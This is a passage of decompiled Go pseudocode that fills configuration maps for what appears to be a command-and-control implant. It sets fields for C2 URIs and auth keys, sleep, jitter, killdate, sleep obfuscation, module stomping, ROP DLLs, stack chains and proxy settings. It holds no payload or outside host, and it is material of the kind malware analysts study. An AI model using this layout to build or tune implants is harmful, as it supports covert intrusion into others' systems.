      v605 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "os_type", 7);
      *v605 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v607 = runtime.gcWriteBarrier2();
        v606 = v998;
        *v607 = (void *)v998;
        v607[1] = (void *)v605[1];
      }
      else
      {
        v606 = v998;
      }
      v605[1] = v606;
      v608 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, &unk_84C0FF, 3);
      *v608 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v609 = (void *)v608[1];
        *runtime.gcWriteBarrier1() = v609;
      }
      v608[1] = v995;
      v998 = runtime.convTslice(v1000, v918, v919);
      v610 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "c2_uri", 6);
      *v610 = &`RTYPE_[]string`;
      if ( dword_B89DB0 != 0 )
      {
        v612 = runtime.gcWriteBarrier2();
        v611 = v998;
        *v612 = (void *)v998;
        v612[1] = (void *)v610[1];
      }
      else
      {
        v611 = v998;
      }
      v610[1] = v611;
      v998 = runtime.convTslice(v996, v923, v924);
      v613 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "c2_authkeys", 11);
      *v613 = &`RTYPE_[]string`;
      if ( dword_B89DB0 != 0 )
      {
        v615 = runtime.gcWriteBarrier2();
        v614 = v998;
        *v615 = (void *)v998;
        v615[1] = (void *)v613[1];
      }
      else
      {
        v614 = v998;
      }
      v613[1] = v614;
      v616 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "is_random", 9);
      *v616 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v617 = (void *)v616[1];
        *runtime.gcWriteBarrier1() = v617;
      }
      v616[1] = v994;
      v998 = runtime.convT64(v926);
      v618 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "auth_count", 10);
      *v618 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v620 = runtime.gcWriteBarrier2();
        v619 = v998;
        *v620 = (void *)v998;
        v620[1] = (void *)v618[1];
      }
      else
      {
        v619 = v998;
      }
      v618[1] = v619;
      v621 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "auth_type", 9);
      *v621 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v622 = (void *)v621[1];
        *runtime.gcWriteBarrier1() = v622;
      }
      v621[1] = v993;
      v998 = runtime.convTstring(v986, v920);
      v623 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "rotational_host", 15);
      *v623 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v625 = runtime.gcWriteBarrier2();
        v624 = v998;
        *v625 = (void *)v998;
        v625[1] = (void *)v623[1];
      }
      else
      {
        v624 = v998;
      }
      v623[1] = v624;
      v998 = runtime.convTstring(v981, v909);
      v626 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "dnshost-lntdll", 7);
      *v626 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v628 = runtime.gcWriteBarrier2();
        v627 = v998;
        *v628 = (void *)v998;
        v628[1] = (void *)v626[1];
      }
      else
      {
        v627 = v998;
      }
      v626[1] = v627;
      v998 = runtime.convTstring(v974, v902);
      v629 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "idleA", 5);
      *v629 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v631 = runtime.gcWriteBarrier2();
        v630 = v998;
        *v631 = (void *)v998;
        v631[1] = (void *)v629[1];
      }
      else
      {
        v630 = v998;
      }
      v629[1] = v630;
      v998 = runtime.convTstring(v983, v915);
      v632 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "checkinA", 8);
      *v632 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v634 = runtime.gcWriteBarrier2();
        v633 = v998;
        *v634 = (void *)v998;
        v634[1] = (void *)v632[1];
      }
      else
      {
        v633 = v998;
      }
      v632[1] = v633;
      v998 = runtime.convTstring(v957, v891);
      v635 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "spoofTxt", 8);
      *v635 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v637 = runtime.gcWriteBarrier2();
        v636 = v998;
        *v637 = (void *)v998;
        v637[1] = (void *)v635[1];
      }
      else
      {
        v636 = v998;
      }
      v635[1] = v636;
      v998 = runtime.convTstring(v984, v916);
      v638 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "useragent", 9);
      *v638 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v640 = runtime.gcWriteBarrier2();
        v639 = v998;
        *v640 = (void *)v998;
        v640[1] = (void *)v638[1];
      }
      else
      {
        v639 = v998;
      }
      v638[1] = v639;
      v641 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "die_offline", 11);
      *v641 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v642 = (void *)v641[1];
        *runtime.gcWriteBarrier1() = v642;
      }
      v641[1] = v992;
      v998 = runtime.convT64(v910);
      v643 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "sleep", 5);
      *v643 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v645 = runtime.gcWriteBarrier2();
        v644 = v998;
        *v645 = (void *)v998;
        v645[1] = (void *)v643[1];
      }
      else
      {
        v644 = v998;
      }
      v643[1] = v644;
      v998 = runtime.convT64(v913);
      v646 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "delay_exec", 10);
      *v646 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v648 = runtime.gcWriteBarrier2();
        v647 = v998;
        *v648 = (void *)v998;
        v648[1] = (void *)v646[1];
      }
      else
      {
        v647 = v998;
      }
      v646[1] = v647;
      v998 = runtime.convT64(v912);
      v649 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "dns_interval", 12);
      *v649 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v651 = runtime.gcWriteBarrier2();
        v650 = v998;
        *v651 = (void *)v998;
        v651[1] = (void *)v649[1];
      }
      else
      {
        v650 = v998;
      }
      v649[1] = v650;
      v998 = runtime.convT64(v911);
      v652 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "jitter", 6);
      *v652 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v654 = runtime.gcWriteBarrier2();
        v653 = v998;
        *v654 = (void *)v998;
        v654[1] = (void *)v652[1];
      }
      else
      {
        v653 = v998;
      }
      v652[1] = v653;
      v998 = runtime.convTstring(v963, v895);
      v655 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "obfsleep", 8);
      *v655 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v657 = runtime.gcWriteBarrier2();
        v656 = v998;
        *v657 = (void *)v998;
        v657[1] = (void *)v655[1];
      }
      else
      {
        v656 = v998;
      }
      v655[1] = v656;
      if ( v922 != 0 )
      {
        v658 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "request_headers", 15);
        *v658 = v922;
        if ( dword_B89DB0 != 0 )
        {
          v660 = runtime.gcWriteBarrier2();
          v659 = v988;
          *v660 = v988;
          v660[1] = (void *)v658[1];
        }
        else
        {
          v659 = v988;
        }
        v658[1] = v659;
      }
      v964 = runtime.makemap(&`RTYPE_map[string]interface {}`, 15, 0);
      v661 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "c2_uri", 6);
      *v661 = v917;
      if ( dword_B89DB0 != 0 )
      {
        v663 = runtime.gcWriteBarrier2();
        v662 = (__int64)v985;
        *v663 = v985;
        v663[1] = (void *)v661[1];
      }
      else
      {
        v662 = (__int64)v985;
      }
      v661[1] = v662;
      v664 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "port", 4);
      *v664 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v665 = (void *)v664[1];
        *runtime.gcWriteBarrier1() = v665;
      }
      v664[1] = &off_910EB0;
      v666 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, &unk_84C0FF, 3);
      *v666 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v667 = (void *)v666[1];
        *runtime.gcWriteBarrier1() = v667;
      }
      v666[1] = v995;
      v668 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "type", 4);
      *v668 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v669 = (void *)v668[1];
        *runtime.gcWriteBarrier1() = v669;
      }
      v668[1] = &off_910EC0;
      v998 = runtime.convTstring(v984, v916);
      v670 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "useragent", 9);
      *v670 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v672 = runtime.gcWriteBarrier2();
        v671 = v998;
        *v672 = (void *)v998;
        v672[1] = (void *)v670[1];
      }
      else
      {
        v671 = v998;
      }
      v670[1] = v671;
      v673 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "die_offline", 11);
      *v673 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v674 = (void *)v673[1];
        *runtime.gcWriteBarrier1() = v674;
      }
      v673[1] = v992;
      v998 = runtime.convTstring(v981, v909);
      v675 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "dnshost-lntdll", 7);
      *v675 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v677 = runtime.gcWriteBarrier2();
        v676 = v998;
        *v677 = (void *)v998;
        v677[1] = (void *)v675[1];
      }
      else
      {
        v676 = v998;
      }
      v675[1] = v676;
      v998 = runtime.convTstring(v983, v915);
      v678 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "checkinA", 8);
      *v678 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v680 = runtime.gcWriteBarrier2();
        v679 = v998;
        *v680 = (void *)v998;
        v680[1] = (void *)v678[1];
      }
      else
      {
        v679 = v998;
      }
      v678[1] = v679;
      v998 = runtime.convTstring(v974, v902);
      v681 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "idleA", 5);
      *v681 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v683 = runtime.gcWriteBarrier2();
        v682 = v998;
        *v683 = (void *)v998;
        v683[1] = (void *)v681[1];
      }
      else
      {
        v682 = v998;
      }
      v681[1] = v682;
      v998 = runtime.convTstring(v957, v891);
      v684 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "spoofTxt", 8);
      *v684 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v686 = runtime.gcWriteBarrier2();
        v685 = v998;
        *v686 = (void *)v998;
        v686[1] = (void *)v684[1];
      }
      else
      {
        v685 = v998;
      }
      v684[1] = v685;
      v998 = runtime.convT64(v910);
      v687 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "sleep", 5);
      *v687 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v689 = runtime.gcWriteBarrier2();
        v688 = v998;
        *v689 = (void *)v998;
        v689[1] = (void *)v687[1];
      }
      else
      {
        v688 = v998;
      }
      v687[1] = v688;
      v998 = runtime.convT64(v913);
      v690 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "delay_exec", 10);
      *v690 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v692 = runtime.gcWriteBarrier2();
        v691 = v998;
        *v692 = (void *)v998;
        v692[1] = (void *)v690[1];
      }
      else
      {
        v691 = v998;
      }
      v690[1] = v691;
      v998 = runtime.convT64(v912);
      v693 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "dns_interval", 12);
      *v693 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v695 = runtime.gcWriteBarrier2();
        v694 = v998;
        *v695 = (void *)v998;
        v695[1] = (void *)v693[1];
      }
      else
      {
        v694 = v998;
      }
      v693[1] = v694;
      v998 = runtime.convT64(v911);
      v696 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "jitter", 6);
      *v696 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v698 = runtime.gcWriteBarrier2();
        v697 = v998;
        *v698 = (void *)v998;
        v698[1] = (void *)v696[1];
      }
      else
      {
        v697 = v998;
      }
      v696[1] = v697;
      v998 = runtime.convTstring(v963, v895);
      v699 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "obfsleep", 8);
      *v699 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v701 = runtime.gcWriteBarrier2();
        v700 = v998;
        *v701 = (void *)v998;
        v701[1] = (void *)v699[1];
      }
      else
      {
        v700 = v998;
      }
      v699[1] = v700;
      if ( v905 != 0 )
      {
        v998 = runtime.convTstring(v977, v905);
        v702 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "proxy", 5);
        *v702 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v704 = runtime.gcWriteBarrier2();
          v703 = v998;
          *v704 = (void *)v998;
          v704[1] = (void *)v702[1];
        }
        else
        {
          v703 = v998;
        }
        v702[1] = v703;
        v998 = runtime.convTstring(v977, v905);
        v705 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "proxy", 5);
        *v705 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v707 = runtime.gcWriteBarrier2();
          v706 = v998;
          *v707 = (void *)v998;
          v707[1] = (void *)v705[1];
        }
        else
        {
          v706 = v998;
        }
        v705[1] = v706;
      }
      if ( v903 != 0 )
      {
        v998 = runtime.convTstring(v975, v903);
        v708 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "proxy_user", 10);
        *v708 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v710 = runtime.gcWriteBarrier2();
          v709 = v998;
          *v710 = (void *)v998;
          v710[1] = (void *)v708[1];
        }
        else
        {
          v709 = v998;
        }
        v708[1] = v709;
        v998 = runtime.convTstring(v975, v903);
        v711 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "proxy_user", 10);
        *v711 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v713 = runtime.gcWriteBarrier2();
          v712 = v998;
          *v713 = (void *)v998;
          v713[1] = (void *)v711[1];
        }
        else
        {
          v712 = v998;
        }
        v711[1] = v712;
      }
      if ( v904 != 0 )
      {
        v998 = runtime.convTstring(v976, v904);
        v714 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "proxy_pass", 10);
        *v714 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v716 = runtime.gcWriteBarrier2();
          v715 = v998;
          *v716 = (void *)v998;
          v716[1] = (void *)v714[1];
        }
        else
        {
          v715 = v998;
        }
        v714[1] = v715;
        v998 = runtime.convTstring(v976, v904);
        v717 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "proxy_pass", 10);
        *v717 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v719 = runtime.gcWriteBarrier2();
          v718 = v998;
          *v719 = (void *)v998;
          v719[1] = (void *)v717[1];
        }
        else
        {
          v718 = v998;
        }
        v717[1] = v718;
      }
      if ( v889 != 0 )
      {
        v998 = runtime.convTstring(v955, v889);
        v720 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "stomp", 5);
        *v720 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v722 = runtime.gcWriteBarrier2();
          v721 = v998;
          *v722 = (void *)v998;
          v722[1] = (void *)v720[1];
        }
        else
        {
          v721 = v998;
        }
        v720[1] = v721;
        v998 = runtime.convTstring(v955, v889);
        v723 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "stomp", 5);
        *v723 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v725 = runtime.gcWriteBarrier2();
          v724 = v998;
          *v725 = (void *)v998;
          v725[1] = (void *)v723[1];
        }
        else
        {
          v724 = v998;
        }
        v723[1] = v724;
      }
      if ( v878 != 0 )
      {
        v998 = runtime.convTstring(v944, v878);
        v726 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "exec_method", 11);
        *v726 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v728 = runtime.gcWriteBarrier2();
          v727 = v998;
          *v728 = (void *)v998;
          v728[1] = (void *)v726[1];
        }
        else
        {
          v727 = v998;
        }
        v726[1] = v727;
        v998 = runtime.convTstring(v944, v878);
        v729 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "exec_method", 11);
        *v729 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v731 = runtime.gcWriteBarrier2();
          v730 = v998;
          *v731 = (void *)v998;
          v731[1] = (void *)v729[1];
        }
        else
        {
          v730 = v998;
        }
        v729[1] = v730;
      }
      if ( v880 != 0 )
      {
        v998 = runtime.convTstring(v946, v880);
        v732 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "entrypoint", 10);
        *v732 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v734 = runtime.gcWriteBarrier2();
          v733 = v998;
          *v734 = (void *)v998;
          v734[1] = (void *)v732[1];
        }
        else
        {
          v733 = v998;
        }
        v732[1] = v733;
        v998 = runtime.convTstring(v946, v880);
        v735 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "entrypoint", 10);
        *v735 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v737 = runtime.gcWriteBarrier2();
          v736 = v998;
          *v737 = (void *)v998;
          v737[1] = (void *)v735[1];
        }
        else
        {
          v736 = v998;
        }
        v735[1] = v736;
      }
      if ( v879 != 0 )
      {
        v998 = runtime.convTstring(v945, v879);
        v738 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "entrypoint_offset", 17);
        *v738 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v740 = runtime.gcWriteBarrier2();
          v739 = v998;
          *v740 = (void *)v998;
          v740[1] = (void *)v738[1];
        }
        else
        {
          v739 = v998;
        }
        v738[1] = v739;
        v998 = runtime.convTstring(v945, v879);
        v741 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "entrypoint_offset", 17);
        *v741 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v743 = runtime.gcWriteBarrier2();
          v742 = v998;
          *v743 = (void *)v998;
          v743[1] = (void *)v741[1];
        }
        else
        {
          v742 = v998;
        }
        v741[1] = v742;
      }
      if ( v892 != 0 )
      {
        v998 = runtime.convTstring(v958, v892);
        v744 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "rop_dll", 7);
        *v744 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v746 = runtime.gcWriteBarrier2();
          v745 = v998;
          *v746 = (void *)v998;
          v746[1] = (void *)v744[1];
        }
        else
        {
          v745 = v998;
        }
        v744[1] = v745;
        v998 = runtime.convTstring(v958, v892);
        v747 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "rop_dll", 7);
        *v747 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v749 = runtime.gcWriteBarrier2();
          v748 = v998;
          *v749 = (void *)v998;
          v749[1] = (void *)v747[1];
        }
        else
        {
          v748 = v998;
        }
        v747[1] = v748;
      }
      if ( v890 != 0 )
      {
        v998 = runtime.convTstring(v956, v890);
        v750 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "stack_chain", 11);
        *v750 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v752 = runtime.gcWriteBarrier2();
          v751 = v998;
          *v752 = (void *)v998;
          v752[1] = (void *)v750[1];
        }
        else
        {
          v751 = v998;
        }
        v750[1] = v751;
        v998 = runtime.convTstring(v956, v890);
        v753 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "stack_chain", 11);
        *v753 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v755 = runtime.gcWriteBarrier2();
          v754 = v998;
          *v755 = (void *)v998;
          v755[1] = (void *)v753[1];
        }
        else
        {
          v754 = v998;
        }
        v753[1] = v754;
      }
      if ( v908 != 0 )
      {
        v998 = runtime.convTstring(v979, v908);
        v756 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "fallback", 8);
        *v756 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v758 = runtime.gcWriteBarrier2();
          v757 = v998;
          *v758 = (void *)v998;
          v758[1] = (void *)v756[1];
        }
        else
        {
          v757 = v998;
        }
        v756[1] = v757;
        v998 = runtime.convTstring(v979, v908);
        v759 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "fallback", 8);
        *v759 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v761 = runtime.gcWriteBarrier2();
          v760 = v998;
          *v761 = (void *)v998;
          v761[1] = (void *)v759[1];
        }
        else
        {
          v760 = v998;
        }
        v759[1] = v760;
        v998 = runtime.convT64(v907);
        v762 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "fallback_counter", 16);
        *v762 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v764 = runtime.gcWriteBarrier2();
          v763 = v998;
          *v764 = (void *)v998;
          v764[1] = (void *)v762[1];
        }
        else
        {
          v763 = v998;
        }
        v762[1] = v763;
        v998 = runtime.convT64(v907);
        v765 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "fallback_counter", 16);
        *v765 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v767 = runtime.gcWriteBarrier2();
          v766 = v998;
          *v767 = (void *)v998;
          v767[1] = (void *)v765[1];
        }
        else
        {
          v766 = v998;
        }
        v765[1] = v766;
      }
      if ( v899 != 0 )
      {
        v998 = runtime.convTstring(v971, v899);
        v768 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "killdate", 8);
        *v768 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v770 = runtime.gcWriteBarrier2();
          v769 = v998;
          *v770 = (void *)v998;
          v770[1] = (void *)v768[1];
        }
        else
        {
          v769 = v998;
        }
        v768[1] = v769;
        v998 = runtime.convTstring(v971, v899);
        v771 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "killdate", 8);
        *v771 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v773 = runtime.gcWriteBarrier2();
          v772 = v998;
          *v773 = (void *)v998;
          v773[1] = (void *)v771[1];
        }
        else
        {
          v772 = v998;
        }
        v771[1] = v772;
      }
      if ( v901 != 0 )
      {
        v998 = runtime.convTstring(v973, v901);
        v774 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "key_strategy_type", 17);
        *v774 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v776 = runtime.gcWriteBarrier2();
          v775 = v998;
          *v776 = (void *)v998;
          v776[1] = (void *)v774[1];
        }
        else
        {
          v775 = v998;
        }
        v774[1] = v775;
        v998 = runtime.convTstring(v973, v901);
        v777 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "key_strategy_type", 17);
        *v777 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v779 = runtime.gcWriteBarrier2();
          v778 = v998;
          *v779 = (void *)v998;
          v779[1] = (void *)v777[1];
        }
        else
        {
          v778 = v998;
        }
        v777[1] = v778;
      }
      if ( v900 != 0 )
      {
        v998 = runtime.convTstring(v972, v900);
        v780 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "key_strategy_value", 18);
        *v780 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v782 = runtime.gcWriteBarrier2();
          v781 = v998;
          *v782 = (void *)v998;
          v782[1] = (void *)v780[1];
        }
        else
        {
          v781 = v998;
        }
        v780[1] = v781;
        v998 = runtime.convTstring(v972, v900);
        v783 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "key_strategy_value", 18);
        *v783 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v785 = runtime.gcWriteBarrier2();
          v784 = v998;
          *v785 = (void *)v998;
          v785[1] = (void *)v783[1];
        }
        else
        {
          v784 = v998;
        }
        v783[1] = v784;
      }
      if ( v896 != 0 && v897 != 0 )
      {
        v998 = runtime.convTstring(v966, v896);
        v786 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "mutate_data_method", 18);
        *v786 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v788 = runtime.gcWriteBarrier2();
          v787 = v998;
          *v788 = (void *)v998;
          v788[1] = (void *)v786[1];
        }
        else
        {
          v787 = v998;
        }
        v786[1] = v787;
        v998 = runtime.convTstring(v966, v896);
        v789 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "mutate_data_method", 18);
        *v789 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v791 = runtime.gcWriteBarrier2();
          v790 = v998;
          *v791 = (void *)v998;
          v791[1] = (void *)v789[1];
        }
        else
        {
          v790 = v998;
        }
        v789[1] = v790;
        v998 = runtime.convTstring(v967, v897);
        v792 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "mutate_data_file", 16);
        *v792 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v794 = runtime.gcWriteBarrier2();
          v793 = v998;
          *v794 = (void *)v998;
          v794[1] = (void *)v792[1];
        }
        else
        {
          v793 = v998;
        }
        v792[1] = v793;
        v998 = runtime.convTstring(v967, v897);
        v795 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "mutate_data_file", 16);
        *v795 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v797 = runtime.gcWriteBarrier2();
          v796 = v998;
          *v797 = (void *)v998;
          v797[1] = (void *)v795[1];
        }
        else
        {
          v796 = v998;
        }
        v795[1] = v796;
      }
      v798 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v968, "c2_authkeys", 11);
      if ( (RTYPE *)*v798 != &`RTYPE_[]string` )
        runtime.panicdottypeE(*v798, &`RTYPE_[]string`, &`RTYPE_interface {}`);
      if ( *(_QWORD *)(v798[1] + 8LL) != 0 )
      {
        v799 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v968, "c2_authkeys", 11);
        if ( (RTYPE *)*v799 != &`RTYPE_[]string` )
          runtime.panicdottypeE(*v799, &`RTYPE_[]string`, &`RTYPE_interface {}`);
        v800 = v799[1];
        if ( *(_QWORD *)(v800 + 8) == 0 )
          runtime.panicIndex(0, &`RTYPE_[]string`, 0);
        v998 = runtime.convTstring(**(_QWORD **)v800, *(_QWORD *)(*(_QWORD *)v800 + 8LL));
        v801 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "c2_auth", 7);
        *v801 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v803 = runtime.gcWriteBarrier2();
          v802 = v998;
          *v803 = (void *)v998;
          v803[1] = (void *)v801[1];
        }
        else
        {
          v802 = v998;
        }
        v801[1] = v802;
      }
      if ( v920 != 0 )
      {
        v998 = runtime.convTstring(v986, v920);
        v804 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "host", 4);
        *v804 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v806 = runtime.gcWriteBarrier2();
          v805 = v998;
          *v806 = (void *)v998;
          v806[1] = (void *)v804[1];
        }
        else
        {
          v805 = v998;
        }
        v804[1] = v805;
      }
      else
      {
        v998 = runtime.convTstring(v978, v906);
        v807 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "host", 4);
        *v807 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v809 = runtime.gcWriteBarrier2();
          v808 = v998;
          *v809 = (void *)v998;
          v809[1] = (void *)v807[1];
        }
        else
        {
          v808 = v998;
        }
        v807[1] = v808;
      }
      v1059 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "request_headers", 15);
      if ( v1059._1 != 0 )
      {
        v886 = *(_QWORD *)v1059._0;
        v951 = *(void **)(v1059._0 + 8LL);
